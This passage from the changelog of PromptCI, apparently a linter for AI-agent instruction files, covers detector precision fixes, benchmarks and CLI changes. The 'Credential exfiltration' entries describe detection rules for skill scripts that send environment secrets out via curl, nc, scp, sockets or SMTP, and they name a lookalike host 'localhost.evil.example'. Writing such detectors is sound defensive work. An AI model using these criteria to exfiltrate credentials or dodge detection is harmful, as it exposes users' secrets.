  [Docs/cli-reference.md](Docs/cli-reference.md) give the line to add to each shell's profile. The
  script is generated from the command tree when the line runs, so it completes every command
  (nested ones too), flag and declared fixed value of the installed version. It is static: the shell
  never runs `promptci` on tab, and printing it writes nothing and makes no network request.
- **`--format`, `--fail-on` and `--fail-on-new` declare their values; help and error wording change
  (#467).** `scan --format`, `scan --fail-on`, `scan --fail-on-new` and `review-diff --fail-on`
  accept exactly the values they did before, and completion now offers them. `--help` lists them
  after the description, as `(choices: "info", "warning", "high", "critical")`. An invalid value
  still exits 1 before any work is done, but the message is now Commander's: `error: option
  '--fail-on <severity>' argument 'blocker' is invalid. Allowed choices are info, warning, high,
  critical.` where it used to read `Error: invalid --fail-on value "blocker". Must be one of: info,
  warning, high, critical`. A script that matches on the old text needs updating.
- **Directive conflicts are unscored hints, warning at most (#412).** "Possible conflicting
  instruction" findings no longer count toward the health score and are never reported at high:
  no labelled precision-corpus set holds a conflict judged right, so their precision is not yet
  measured (#443 collects examples so they can be scored again). Version and
  competing-technology conflicts are unchanged.
- **Conflicting directives read sentence roles and the load model (#412).** A directive word now
  counts only in a sentence that gives a rule (a directive or a conditional) or states the project's
  practice ("We use Redux", "This project uses Lombok"); headings, table cells, examples, questions
  and pointers to other documents are skipped, a list item that is one quoted rule is read as that
  rule, and a description pairs only with its mirror (two copies of one statement whose polarity
  word drifted). A prohibition of a subcommand (`make test`) no longer conflicts with endorsing the
  tool (`make`). Pairs are placed with the load model's `shareLoadSet`: when one side is loaded only
  for part of the work (a scoped rule against an always-loaded file) the finding says so, and files
  no agent loads together are still reported as information. On the precision corpus the train
  sets report no conflict (was 1, labelled wrong) and the holdout set 10 instead of 18.
- **A one-letter shell variable is a template-slot git ref (#412).** `…/r.git@$X` is read as a pin
  the reader fills in, like `@${REV}`, instead of an unpinned branch.
- **Negative-instruction ratio counts rule sentences (#412).** The negative-overload hint keeps its
  definition (more than 40% of at least 8 directives are prohibitions) but counts directives from
  the sentence-role layer: only rule sentences count, and a rule's polarity is its leading verb's.
  Descriptions ("this module never checks membership"), headings, table cells, quoted examples,
  questions and a negation inside a condition no longer count as prohibitions, and positive
  directives without a marker word now count. The share reported is lower and far fewer files pass
  the threshold: on the precision corpus the train sets report 2 findings instead of 30 and the
  holdout set 6 instead of 38. It stays unscored information.
- **Unpinned remote dependency: template refs are pins (#412).** A git source whose ref is a
  template slot the reader fills in (`…/tool@<tool-revision>`, `@{{ rev }}`, `@${TOOL_REV}`)
  names a pin from the run's own record and is no longer reported as unpinned. On the precision
  corpus the check reports 7 findings on the train sets, all right (was 8, 7 right); the holdout
  set is unchanged (8, 2 right).
- **Competing technologies read sentence roles (#412).** A term now counts only in a sentence that
  makes a claim, outside code spans, quotations and link text. Headings alone, table cells,
  examples, references and prohibitions ("Do not add Zustand stores") do not choose a technology;
  a heading still lends its term to the rule under it. A file-naming pair needs both sentences to
  be about files ("kebab-case files" and "PascalCase classes" do not clash). At least one side must
  still be a rule; the clause after a prohibition ("Never use Redux; use Zustand") and list items
  under a rule ending in a colon still choose. On the precision corpus the check reports no
  findings on the train sets instead of 1 and 1 on the holdout set instead of 4, none of them
  labelled right.
- **"Do not edit" header needs a header (#412).** The do-not-edit and misleading auto-generated
  header checks now count "do not edit / modify / change" only as a header about the file: inside
  an HTML comment, or followed by nothing but "this file", "manually", "by hand" or punctuation in
  its sentence. A content rule that starts the same way ("Do not change the design system tokens
  without review") is no longer reported. On the precision corpus do-not-edit reports no findings
  on the train sets instead of 2 (both wrong) and 1 on the holdout set instead of 2 (both wrong).
- **Stale instructions read sentence roles (#412).** Years, cleanup keywords, "deprecated" and
  old versions are matched sentence by sentence, so a match no longer joins two lines ("Node" at
  the end of one line and a list number on the next) and the negation look-back stays inside the
  sentence. Headings, table cells, examples, references, quotations, link text and prohibitions
  ("do not add workarounds") are skipped; HTML comments are still read. On the precision corpus
  the check reports 4 findings on
  the train sets instead of 6 and 2 on the holdout set instead of 3; none of either was labelled
  right, so it stays an unscored hint.
- **Buried critical reads sentence roles (#412).** The hint is reported only when one of the
  high-severity lines in the bottom half of the file starts a rule, or a heading that is itself a
  prohibition ("### Must Not"), read by the sentence-role layer; a file whose late hits are all
  descriptions ("preserving critical context") or topic headings ("## Critical sections") is no
  longer reported. The evidence cites that rule. On the precision corpus: train sets 10 findings,
  9 right (was 13, 9 right); holdout 11, all right (was 13, 12 right).
- **Vague guidance reads sentence roles (#412).** A vague phrase counts only inside a sentence
  that gives guidance: a rule, or a bare noun phrase in a list introduced by a colon (a values
  list). Headings, table cells, descriptions ("this forum discusses best practices"), a rule's
  leading label, pointers to other documents, code spans, quotations and link text are skipped.
  "Be careful" followed by the hazard ("be careful not to ...") is concrete. A list after a colon counts
  only when its lead-in sets a norm ("must meet these standards:"). On the precision corpus the
  check reports 4 findings on the train sets instead of 19 (1 right in each), and 3 on the holdout
  set instead of 7 (3 right, was 4).
- **Format migrations leave link stubs alone (#410).** On a checkout without symlink support,
  a `.cursorrules`, `.cursor/rules/*.md` or `.junie/guidelines.md` that is a committed link is
  now treated as the link it stands for: the finding still explains the change but no longer
  offers to move the stub, which would move the link and leave its text behind. A root
  `CLAUDE.md` or `AGENTS.md` that is such a link gets no "remove the CLAUDE.md mirror" finding,
  as a real symlink already did not. A real symlink to a file the scan did not discover, and a
  file reached through a symlinked directory, are treated the same way. When the loader checks
  whether a linked `CLAUDE.md` names an `AGENTS.md` Claude Code skips, a relative path in its text
  is now read from the directory of the file the text comes from, as #411's path checks read it.
- **Precision benchmark in CI (#409).** A Precision benchmark workflow runs the train sets on pull
  requests that touch the scanner or the corpus, nightly and on demand, and the holdout sets on
  version-bump pull requests; it fails when scored precision on a set drops by more than 2 points.
  The benchmark README covers adding a repository, labelling it and promoting a set from holdout
  to train, and CONTRIBUTING's detector checklist points at it. No change to scan output.
- **Precision benchmark (#409).** `pnpm bench:precision` scans a labelled corpus of 32
  open-source repositories (shallow clones at pinned commits, made at run time) with a built
  `@promptci/core` and reports how many findings are right, per set and per check, scored and all,
  against the committed v0.5.1 baseline. Sets are marked train or holdout; holdout sets report
  numbers only. See [benchmarks/precision/README.md](benchmarks/precision/README.md). No change to
  scan output.
- **Labelling tools for the precision benchmark (#409).** `pnpm bench:label add` starts a corpus
  file for a new repository, `brief` writes the labelling brief for its unlabelled findings, and
  `validate` checks label files (schema, one label per finding with `--scan`, reasons and evidence
  on train sets only). No change to scan output.
- **`promptci report <finding-id>` (#413).** Turns a finding you believe is wrong into a
  prefilled false-positive issue on SeriousGeese/PromptCI. It reads the finding from the last
  scan's `.promptci/report.json` (or `--report <file>`), prints a GitHub new-issue URL with the
  finding id, its category, title, severity and location, the instruction line it points at and
  the PromptCI version filled in, and with `--open` opens it in your browser. The command makes
  no network request and skips the daily update check: nothing is sent unless you submit the
  form, which you can edit first. No absolute path is included, a security finding is quoted only
  by its redacted evidence, and token-shaped text on a quoted line is masked.
- **Scoring variants in the precision benchmark (#409).** `pnpm bench:precision --scoring all`
  reports, per set, the share of health-score points that come from findings labelled right under
  binary scoring and two measured-weight variants (per-check Wilson lower bound from the train
  sets, committed as `weights-v0.5.1.json`; `--write-weights` refreshes it). Neither variant beats
  binary on the holdout set, so there is no scanner option. No change to scan output.
- **One repository map for the path and command checks (#411).** Where packages live is now read
  once per scan into a repository map (`packages/core/src/repo-map.ts`) that command-validity and
  dead-references share, instead of each walking the tree its own way. The walk now reaches 50,000
  directories and 32 levels (it stopped at 2,000 and 12), so in a large monorepo a script defined in
  a deeply nested package is found where it is, rather than the check reporting that it could not
  see the whole repository. No finding changed on the 32 labelled corpus repositories.
- **"Possible reference to missing script" reads the repository layout (#411).** In a repository
  without a root package.json, ci-alignment no longer reports a script that a nested package defines
  (`ui/package.json`, a separate workspace under `products/`), and it reads commands the way the
  command checks do (code spans, shell blocks, "run pnpm …"), so a noun such as "pnpm commands" in
  prose is not a script. Findings now carry the line of the command.
- **Commands placed by the steps before them (#411).** "Command may need a working directory" now
  reads an earlier step of the same list that says to change directory ("navigate to the `docs`
  subdirectory", a lone `` `cd apps/vscode` ``) as placing the commands after it, as it already read an
  earlier `cd` in the same block. A `cd` chained to another command (`cd x && npm test`) still places
  only that command, and "from the repository root" still wins. Files a command runs (`node x.mjs`,
  `bun x.ts`) are now looked up in the directories the text names too, so a file under a heading that
  names its package is no longer reported missing; a file that exists only in a package nothing near
  the command names is reported as "Command may need a working directory" (info, same finding id)
  instead of "Possible reference to missing command or file".
- **Paths read from where the text puts them (#411).** Dead references, skill dead
  references and skill missing-script now try the directory the surrounding text points
  at (a heading or lead-in naming a package, a `cd` earlier in the block or in an earlier
  step), the root of the one package that holds the path, and a subdirectory a skill names
  as its reference base; the repository must confirm each. A link scanned under its own
  name also resolves from the real file's directory. Markdown links are never moved, and a
  path two packages hold is still reported. On the labelled corpus this removes 30
  findings, all labelled wrong, and adds none.
- **Framework packs read where project files sit (#411).** The .NET, Go and Rust packs
  no longer treat a repository as that stack because its instructions mention it: when
  the repository map saw the whole tree and found no `.sln`/project file, `go.mod` or
  `Cargo.toml` outside fixtures, docs, vendored or hidden trees, the pack is off. A
  project file in a source directory still enables it; one only under `samples/` or
  `examples/`, a linked one, or an incomplete map keeps the old mention rule, and
  `--project-type dotnet` always wins. The repository map now records .NET solution and project
  files.
- **Installing this repository's own package is not a package-manager mismatch (#410).**
  `npm install @scope/pkg` (or `yarn add`, `bun add`) where every package named is one the
  repository's own manifests declare is how a user installs the published package, as a package
  README says, not a command for working in the repository. It no longer counts toward "Possible
  package manager mismatch". A bare install, or one that names any other package, still counts.
- **Per-file guidance checks judge what the agent reads with the file (#410).** "No behavioral
  guidance in X" and "Missing critical guidance ... in X" now look at every file X's agent loads
  with it, not at X alone.
  - A `.github/copilot-instructions.md`, `.clinerules` or Cursor rule beside an `AGENTS.md` its
    agent reads is no longer reported for rules that AGENTS.md states.
  - A `CLAUDE.md` that links to, or copies word for word, the `AGENTS.md` another agent reads in
    the same directory is not judged apart from it. Its gaps are the repository's, which the
    repository-level practices finding reports.
  - A file with no rules of its own that its load set settles gets no "Missing critical guidance"
    findings: a rule the set lacks is missing from the file that supplies the rules.
- **Link stubs resolve where instruction text is read (#410).** On a checkout without symlink
  support, git writes a committed link as a small file that holds the target path. A file in that
  state now reads the same as the link it stands for, at every point the scan reads it.
  - An `@` import target that is such a stub is counted as the file it links to, not as the path
    text (#403).
  - A `CLAUDE.md` (or another discovered name) that links to a file the scan patterns do not cover
    is scanned with that file's text. The file records where its text comes from in the new
    `InstructionFile.realRelativePath`, as an alias does, so checks can resolve relative
    references from the real file's folder (#411).
  - A stub that dangles, names a directory, or leaves the repository is scanned as before.
  - A one-line file that git tracks as a regular file is still read as itself.
  - Checkouts with symlink support see no change.

## 0.5.1

A precision release. A labelled audit of 26 open-source repositories found that most findings from
the path and command checks were wrong on repositories they had not been tuned on, so those checks
now report as unscored hints (#395), several misreads are fixed, and pull-request review gains a
check for references a change breaks (#397). Health scores rise for most repositories: the hint
checks no longer cost points. On the labelled sets, scored findings went from about 30% right at
0.5.0 to 71-86% right.

No supported export of `@promptci/core` was removed. `diffInstructionChanges` and the exports
`promptci review-diff` uses for broken references are now supported (see Docs/core-api.md).

- **Dead-reference findings read git history (#398).** When a referenced file is missing, the
  scan looks up its exact path in the repository's history: one pass per scan of local git
  commands, run only when a dead reference is found. Renamed, the finding says where it moved
  and in which commit, following a chain of renames to the name that exists now; when every
  rename kept at least 90% of the file, `promptci fix` can re-point the reference there (a looser
  rename is named with its similarity, as text only, and replaces the basename guess). Removed,
  the finding adds the commit to what it said before. A path history never saw reads as before.
  Nothing changes on a shallow clone, without git, or when the scan root is not the top of the
  work tree. The findings stay unscored (#395); whether renamed ones should count is a separate,
  measured decision.
  - Bounded: the most recent 10,000 commits, in topological order; a finding notes when that
    limit cut the search short. A git failure, a 60-second timeout or an oversized log reads as
    no history. Renames made only while resolving a merge are not seen.
  - No network: lazy fetching is switched off (git 2.44 and later), and a partial clone with a
    blob filter compares object ids only, so it reads no missing blob on any git version. It
    therefore detects only moves without edits, and says so on a removal. A partial clone with
    any other filter is not read.
  - Safe on a repository you do not trust: git runs with no inherited `GIT_*` variable, without
    the user's global or the system config, and with every setting that could run a program
    (external diff and attribute diff drivers, textconv, pager, hooks, fsmonitor, signature
    checks) or reach a remote pinned off on the command line, which outranks the repository's own
    `.git/config`. A repository owned by another user is refused by git's ownership check and
    reads as no history.
  - `ScanInput.gitHistory: false` turns it off for library callers; a scan given `knownPaths`
    never runs git.

- **Command checks read the CI workflows as ground truth (#399).** A documented command that a
  workflow runs in the same directory (the step's `working-directory`, the job's or workflow's
  `defaults.run.working-directory`, or a `cd` earlier in the script) is never reported, however its
  package manager spells it (`pnpm test` and `pnpm run test` are one command). A command quoted in
  an `echo` message does not count as one CI runs.
  - `just <recipe>` is checked against the nearest justfile, like `make <target>` against the
    Makefile. A justfile that uses `import`, `mod` or `set fallback` is not judged.
  - New finding: a package-manager command that runs the `test`, `lint`, `build`, `typecheck` or
    `format` script which CI runs in the same directory only with another package manager, when
    the lockfile or `packageManager` field names CI's manager too ("Command may not match CI").
    At most one per file and manager, and never for a command a workflow runs itself. It stands
    down when the "Possible package manager mismatch" finding already reports that manager in the
    same file, so one mismatch is reported once.
  - Every command finding now carries a tier tag after `unscored`: `command-tier:manifest` (the
    manifest for the command's directory exists and does not define the script, target or recipe),
    `command-tier:ci-contradiction`, or `command-tier:hint` (anything else). All stay unscored
    until a tier is about 80% right on repositories it was not built against.

- **A symlinked CLAUDE.md counts for the "Claude Code may not read this AGENTS.md" check (#394).**
  A `CLAUDE.md -> AGENTS.md` link (or, on a checkout without symlink support, the stub git
  records as mode 120000) is now listed as a Claude memory file. When the file it links to names a
  nested AGENTS.md by path, that AGENTS.md is no longer reported. A linked file that only names
  itself ("keep this AGENTS.md current") still leaves a nested AGENTS.md reported.

- **Path and command checks are unscored hints (#395).** Findings from four checks now carry the
  `unscored` tag: they are still reported in the report, `report.json`, SARIF and the baseline,
  but cost no health-score points and rank after every scored finding in top fixes.
  - The checks: dead references in instruction files (`dead-ref-*`), files a skill references
    that do not exist (`ai-config-skill-dead-ref-*`), command validity (`cmd-validity-*`,
    including the working-directory note) and outdated content ("Instruction may reference
    outdated content", `stale-*`). The "check incomplete" and "Could not parse" findings these
    checks emit are unscored too.
  - Why: on 16 repositories nobody had tuned the checks on, 4% of the instruction-file dead
    references were right (5 of 107), 3% of the skill ones (1 of 32), 22% of command findings
    (8 of 35) and none of the outdated-content ones (0 of 5). Each round of fixes removed the
    shapes it saw, and the next set of repositories brought new ones. The other checks held up on
    the same repositories (large files 55 of 57, total context 6 of 6).
  - Policy: a check counts toward the health score only once it is about 80% right on
    repositories it was not tuned on.
  - Severity is unchanged and stays at `warning` or below, so `--fail-on high` never gates on
    these findings. `--fail-on warning` and `--fail-on-new warning` still do. Health scores rise
    on repositories that had these findings. Finding ids and baseline fingerprints do not change.
  - The skill frontmatter check stays scored; its parser is fixed in #393.

- **Frontmatter values that span lines are read as YAML reads them (#393).** A flow mapping or
  sequence (`{...}` / `[...]`, trailing commas included) that continues over several lines, a plain
  value continued on more-indented lines, a quoted value that spans lines, and a value that starts
  on the line after its key no longer raise a frontmatter structure finding (on a skill, subagent
  or rule file alike). A flow collection that reaches the closing `---` without
  closing, a mismatched bracket, text after the closing bracket or quote, and an unclosed quoted
  value are now reported by name, with the line the value opened on. A tab-indented continuation
  line and a missing closing `---` are still reported.
- **The pull request gate reports references a change breaks (#397).** `diffInstructionChanges`
  takes four new optional inputs (`deleted`, `renamed`, `headPaths`, `manifests`) and returns
  `brokenReferences` and `removedCommands`: a link, `@path` import, code-span path or skill bundled
  file on the head ref that resolved to a file the change deletes or renames, and a command whose
  package script, Makefile target or justfile recipe the change removes. Only references that
  resolved on the base ref and not on the head ref count. A rename carries the new path and, when
  every occurrence can be rewritten exactly, `fixEdits`. Links, live `@path` imports, skill files
  and commands block; `@path` mentions, code-span paths, layout entries and sample text are for a
  person to read. `promptci
  review-diff` now runs it (JSON `brokenReferences`), and a blocking one fails
  `--fail-on-regression`. `diffInstructionChanges`, `InstructionChangeInput`,
  `InstructionChangeReport`, `InstructionChangeFinding`, `GateFile` and `GATE_MAX_FILE_BYTES` move
  from internal to supported exports ([Docs/core-api.md](Docs/core-api.md)).
- **Fewer false command-validity findings (#388).**
  - A `./target/<profile>/<bin>` command is no longer reported missing when the same instruction
    file runs a fenced `cargo build` that writes that profile (`debug` by default, `release` for
    `--release`, the profile name for `--profile`) from the repository root, beside a `Cargo.toml`.
    The same path in a file with no such build, or a profile the file never builds, is still
    reported.
  - The paragraph just above a Markdown table now introduces every row, as one introduces a fenced
    block: "Run these from within `packages/x`:" places the table's commands there (a real table
    only, with a delimiter row). A named
    directory that does not define the script still gets the working-directory note.
  - "Run `pnpm build:watch` in the package folder" (or "from within a package directory") no longer
    gets the working-directory note when a declared workspace package defines the script. A
    negated sentence, or a script only a non-workspace directory defines, still does.

- **Agent practices written in plain language, and file names with the wrong case (#389).**
  - "Some common agent-practice guidance was not found" now recognises a few common plain-language
    forms: a check run before a hand-off ("Before committing, run the formatter and linter", or
    "run these before you open a pull request:" followed by a list of lint and test targets);
    scope control ("Keep your changes minimal", "Prefer smaller, focused updates", "One logical
    change per PR", "avoid drive-by changes", "never ... as part of an unrelated change"); and
    "When in doubt, ask". Near misses are still reported: a file that only says where the tests
    live, "When in doubt, use the default", or "unrelated test failures". These forms clear a
    "not found" line but do not make a file the source of a new per-file gap finding.
  - Instruction and config files are matched only with the case their directory records. On a
    case-insensitive filesystem (Windows, default macOS) a lower-case `tools.md` user guide was
    read as the `TOOLS.md` persona file, which a Linux checkout never did.
  - "No security or secret-handling rules found" now counts a list item labelled Security over
    some guidance (`3. **Security** - unescaped values reaching the shell`), like a Security
    heading. A mention of the word, or `- **Security**: TBD`, still does not count.

- **Fewer false dead-reference findings on unseen repositories (#387).** A check on five repositories
  the detector had never been tuned against found 22 of 23 findings wrong. Each shape below now
  stays silent; its near miss is still reported:
  - a link to a lone page name behind one `./` or `../` inside a ```` ```markdown ```` fence, or in
    a code span holding nothing but the link (`` `[Panel](./panel.md)` ``), is example syntax for
    another page, whose directory the file does not say. A target that spells out directories
    (`./docs/guide.md`), a link in a longer code span, and a link in any other fence or in prose,
    is still checked;
  - the code spans that open a list item under a heading such as "Do Not Modify" or "Out of scope"
    ("- `CHANGELOG.md`, `README.md` at the root") name files to leave alone. A later span on the
    item, an item there that opens with words ("Regenerate with `scripts/gen.sh`"), and the same
    wording in a body sentence ("a manual edit is overwritten"), are still checked;
  - a bare list of five or more AI tool instruction-file names (`AGENT.md`, `GEMINI.md`, ...) at one
    indent says which files a tool reads. A list whose items describe the repository's own files
    is checked;
  - a bare file name that follows a `node_modules/...` directory, or a gitignored directory written
    with a trailing `/`, in the same clause ("read the docs in `node_modules/pkg/docs/` (start with
    `intro.md` there)") is a file inside it, present only after install or a build. A name in the
    next sentence or clause (after `;` or ", then"), before the directory, or beside a committed
    directory, is checked;
  - a code-span path written relative to the import package the file's own `pyproject.toml`
    declares (hatch `packages`, poetry `packages`, or a package with an `__init__.py` under a
    setuptools `package-dir` or `packages.find` root) resolves when exactly one declared package
    has the whole path: `lib/x.py` in the root CLAUDE.md for `src/pkg/lib/x.py`. A path only a
    nested or sibling package has, or one two declared packages both have, is still reported.

- **Fewer false Node.js version findings (#380).** The `engines.node` check and the Node.js rows of
  the version-conflict check now read a version the same way:
  - the `engines.node` check takes the #371 rule from the conflict checks: the number belongs to
    "Node" only on the same line or across one hard wrap inside a paragraph. A heading ending in
    "a New Node" followed by a numbered list item `1.` no longer reads as "Node 1". A wrapped
    sentence that ends in the version ("Requires Node" / "18.") is still read: a wrapped number
    counts as a list item only where CommonMark lets an ordered list start (at 1, or under
    another list item), and only when text follows the marker;
  - both checks treat "built into Node 24", like "added in Node 18" (in any case, so "Added in"
    too), as a fact about that release, not the version the project needs. "Built into" must sit
    directly before the name, so "built into a Node 16 image" is still read. "Built on Node 18",
    "built with Node 18" and "ships with Node 18" are still read as versions;
  - the one-word gap allowed after "added / removed / introduced / deprecated in" no longer
    crosses punctuation, in the conflict checks too: "added in v2.0, Python 3.12" now reads
    Python 3.12, and "removed in March. Node 18 is required." reads Node 18;
  - the `promptci fix` rewrite leaves those mentions alone too.

  A Node.js version below `engines.node` on its line or across a hard wrap, and two files naming
  different Node.js majors, are still reported.

- **Symlinked files and directories read the same on every checkout (#379).** A held-out
  precision check found misreads in repositories that link their nested CLAUDE.md files to
  AGENTS.md and their skill directories to `.agents/skills/`:
  - a nested CLAUDE.md now counts a symlinked root CLAUDE.md as the ancestor memory file it
    is, so it is no longer judged alone for behavioral guidance;
  - on a checkout without symlink support (Windows with `core.symlinks = false`), a file
    that git's index records as a symlink is followed like the link when a path runs through
    it (`skills/x/SKILL.md` through a linked `skills/x`), and is not audited as a skill or
    other agent config file, exactly as a real link is not;
  - a file now counts as such a link only when an index PromptCI could read in full records
    it with mode 120000. Index version 4 is now read. A repository config with
    `core.symlinks = false` no longer counts on its own, and neither does a missing, split
    or unreadable index. A one-line file such as a `TODO` SKILL.md is read as written.

- **Credential exfiltration: loopback-only scripts are no longer reported (#381).** A skill
  script that copies the environment into a child process it starts, and only talks to
  `localhost`, `127.0.0.0/8`, `::1` or `0.0.0.0`, was reported at `high` as a possible
  credential-exfiltration path. It is now skipped, but only when the file shows that it reaches
  loopback alone: at least one loopback destination, no other URL or quoted host name anywhere in
  the file (quoted file names such as `"server.js"` aside), every `curl`/`nc`/`scp`/socket/SMTP
  call aimed at loopback, no command-line parsing in a Python/JS/Ruby script, and no network call
  that takes its destination from the environment on the same line. A file that also sends to a
  remote host, a lookalike host such as `localhost.evil.example`, a URL built from a host
  variable, or a destination held in `$1` or an unset variable is still reported. The check still
  looks at one file at a time.

- **Credential exfiltration: loopback-only scripts drop to `warning` (#381).** A skill script
  that copies the environment into a child process it starts, and only talks to `localhost`,
  `127.0.0.0/8`, `::1` or `0.0.0.0`, was reported at `high` as a possible credential-exfiltration
  path. It is still reported, but at `warning`, with evidence saying every destination found is
  local and asking you to confirm nothing else is reached. This is a downgrade, not a removal: a
  destination the checks cannot read (a URL in a variable, read from a file or config) can sit
  beside a loopback call.

  The downgrade applies only when the file shows it reaches loopback alone:
  - at least one loopback destination;
  - no other URL, scheme-relative URL or quoted host name anywhere in the file (quoted file names
    such as `"server.js"` aside);
  - every `curl`/`nc`/`scp`/`ssh`/socket/SMTP call aimed at loopback, checked per command segment;
  - no DNS lookup, decoder (`base64`, hex, `chr`, a reversed string), proxy setting, publish or
    push (`git push`, `npm publish`, `gh gist`);
  - no command-line parsing in a Python/JS/Ruby script;
  - no network call that takes its destination from the environment on the same line.

  Everything else stays `high`: a remote send next to a localhost call, a lookalike host such as
  `localhost.evil.example`, a URL built from a host variable, `$1` or an unset variable, a
  dotless host after `nc`. The check still looks at one file at a time.

- **Monorepo paths are read the way they are written (#378).** A held-out precision check found
  most broken-reference findings on monorepos were package-relative paths. The checks now:
  - resolve a multi-segment code-span path (`plugins/loader.py`, `airflow/cli/parser.py`) inside
    the instruction file's OWN package: the nearest directory at or above it with a
    `package.json`, `pyproject.toml`, `setup.py`, `setup.cfg`, `Cargo.toml` or `go.mod`. It may be
    written relative to the file's directory or the package root (or one directory below
    either), the package's `src/` directory or, for a nested package, anywhere in its `src/`
    tree, or the `src/` directory of a Python project the package's pyproject.toml declares as
    a uv workspace member. The whole written path must match. A file only a sibling package has,
    a path that lost a directory (`tests/x.py` for `tests/pax/x.py`), and a file found only
    elsewhere in the tree (`scripts/deploy.sh` for `tools/scripts/deploy.sh`) are still
    reported. A copy under a fixture, test, example or vendor tree does not count;
  - read `@scope/name/src/x.ts` inside the workspace package named `@scope/name`, and treat an
    extension-less `@scope/name/sub` (no trailing slash) as an import specifier. A file the
    package does not have is still reported;
  - no longer read an `@` inside a path (`packages/@scope/db/AGENTS.md`) as an @-file reference,
    or `en.json` as `en.js`;
  - skip a code span the line says is absent ("the repo has no `CLAUDE.md`."), `Your<Name>` and
    `<kind>-name` stand-ins (`nodes/YourService/`, `skills/skill-name/SKILL.md`), `v`-prefixed
    date templates (`vYYYY_MM_DD.py`), and, in skills, `path/to/...` and, outside the skill's
    own `scripts/`, `references/`, `assets/`... directories, `foo`, `bar`, `baz` or `qux` file
    names;
  - place a script in the package.json nearest above a nested instruction file, read a lone
    `./x.ts` code span beside the file that names it, and drop a standalone `…` argument before
    judging a command, so `yarn …` is not a missing script but `pnpm run nope …` still is.

- **Fewer false conflict findings.** The detector precision audit found every conflict finding
  on the audited repositories misread (#371). The conflict checks now:
  - treat "don't use X to do Y" as a prohibition for that purpose, like "don't use X for Y", so
    it is no longer paired with an ordinary "use X". "Use X to do Y" against "don't use X to do
    Y" is still reported;
  - report a pair of opposite directives once. Two sentences that matched more than one pair
    definition ("Always use X" / "Never use X") were reported once per definition, the second
    time often at `warning`;
  - read a version only when the number belongs to the name: on the same line, or across one
    hard wrap inside a paragraph. A heading ending in "to Python" followed by a numbered list
    item `1.` no longer reads as "Python 1".

  Opposite directives without such a purpose ("use X" against "don't use X", "always" against
  "never push directly to main") and different major versions are still reported.

- **More path and command misreads removed (#373).** Following the precision audit's remaining
  rows:
  - a file a step says to remove ("**Remove `DRAFT.md` before opening the PR**") is not reported
    as missing; "Do not remove `x.md`" and "Remove `x.md` from the index" still are;
  - a tool's config names listed as alternatives, "the `a.toml`, `b.toml`, or `.b.toml` file":
    a missing name whose hidden-file twin is in the list is not reported when another name in
    the list exists beside the instruction file or at the root. Lists with mixed extensions, a
    path, or no twin are judged name by name as before;
  - a skill path under a run-time directory the skill's own text creates (`work_dir="$(mktemp
    -d)"`, then `$work_dir/report/diff.json`, in SKILL.md or a markdown file it links in its
    directory) is a download, not a bundled file. A variable the text never creates, one that
    names the checkout, plugin, skill or home directory, and the skill's own `scripts/`,
    `references/`… files are still checked;
  - `node dist/cli.js` and similar: a file inside a build-output directory (`dist`, `build`,
    `out`, `target`, `.next`, …) that `.gitignore` ignores is build output, not a missing file.
    A rule such as `*.js` or `/scripts/` does not count;
  - `./my_project/pyproject.toml` is no longer read as a missing script either;
  - a nested instruction file such as `packages/x/AGENTS.md` places its scripts in its own
    package, so `npm run build:x` defined there no longer asks for a working directory.

- **Fewer false "broken file reference" findings.** The dead-reference and skill checks no
  longer report several shapes that the detector precision audit
  ([Docs/research/detector-precision](Docs/research/detector-precision/README.md)) found misread
  on real repositories:
  - a code span used as a link label (the link target is checked instead);
  - template names such as `0.MINOR.x.md`, `YYYY-MM-DD.md` and `./my_project/...`;
  - a file the text asks the reader to create, including "Create `x.yml`:" steps and a name
    wrapped onto the next line;
  - per-run output listed under a templated directory ("Artifacts in `runs/<run>/`: `run.json`");
  - a model id such as `provider/model-5.3` in a skill;
  - a skill path that shortens a file the repository has elsewhere, such as `reactivity/batch.js`.

  A skill's own `scripts/`, `references/` or `assets/` files are still checked where they should
  be. A copy inside another skill never counts.

- **Behaviour change: the GitHub Actions pinning check is off by default (#370).** The
  `action-pin-*` findings (unpinned `uses:` references in workflows and composite actions) read
  CI configuration, not the instruction files an agent loads, so the default scan no longer
  reports them.
  - **Upgrading:** to keep these findings, add `"actionPinning": true` to
    `.promptci/config.json`. The `scan`, `score`, `badge`, `fix` and `review-diff` commands read
    it; `review-diff` is what the GitHub Action runs, so a committed config covers the Action.
    The MCP server does not read `.promptci/config.json` and runs without the check.
  - **Library callers** of `scan()` from `@promptci/core` must pass `actionPinning: true` to keep
    the check. See [Docs/cli-reference.md](Docs/cli-reference.md#actionpinning-config-key).
  - The findings were already unscored, so the health score does not move, and a baseline that
    holds them sees them as resolved, never as new.

- **"Missing .promptci/ ignore in .gitignore" only where the repository uses PromptCI (#370).**
  It is now reported only where `.promptci/` holds a file a repository keeps on purpose
  (`config.json`, `baseline.json` or `custom-rules.json`). A repository that has never set
  PromptCI up has nothing of PromptCI's to commit, and the reports a `promptci scan` writes there
  do not count, so a second scan reports the same as the first. This finding is scored, so such
  repositories may see a slightly higher health score; a baseline that holds it sees it as
  resolved.

- **Heuristic checks: fewer misreads, and two now hints (#372).** On the same audit the scored
  heuristic checks were mostly wrong. These shapes are no longer reported:
  - duplicates: short pointer sections (at most two lines, each with a link) that link to
    different pages and say different things ("for the parser, see its guide"; "for the
    formatter, see its guide"), and a heading that is a prefix of another at a different level
    (a `# Name` title and its `## Name Overview`). The same paragraph pasted twice with only its
    link swapped is still reported;
  - stale instructions: a rule against workarounds or hacks ("prefer fixing the cause over adding
    a workaround"), "hack" as a verb, and a year that is part of a listed link (a talk or post
    title, or its address). A workaround marked temporary or tied to a bug ("workaround until …",
    "workaround for the upstream bug", "workaround for #12"), "a hack", "HACK:", "(temporary)"
    and "remove when …" are still cleanup markers;
  - missing context: `bun` setup commands; a security heading over some guidance now counts as
    security guidance (an empty one or "TBD" does not); file names (`AI_POLICY.md`) and name
    families (`APP_*`) are not environment variables; "JWT" alone no longer marks a project as
    holding keys to rotate (a JWT secret or key, a JWT signed with a shared secret, or HS256
    still does);
  - CI alignment: steps of workflows that run on neither a pull request, a push nor another
    workflow's run (comment-triggered, manual, release, schedule, a push of tags only, and
    reusable workflows that only such workflows call) are not counted as checks the instructions
    must name. A reusable workflow nothing in the repository calls still counts, since another
    repository may run it. "An npm monorepo" is not a script, and a script run after
    `cd <dir> &&` belongs to that directory. A finding that stays keeps its baseline
    fingerprint: its evidence still lists every step that runs the task.

  Two checks are now unscored `info` hints, shown but left out of the health score:
  - **vague guidance**: none of its six findings on ten repositories was a real problem.
    **Behaviour change:** set `vagueGuidanceSeverity` to `warning` in `.promptci/config.json` to
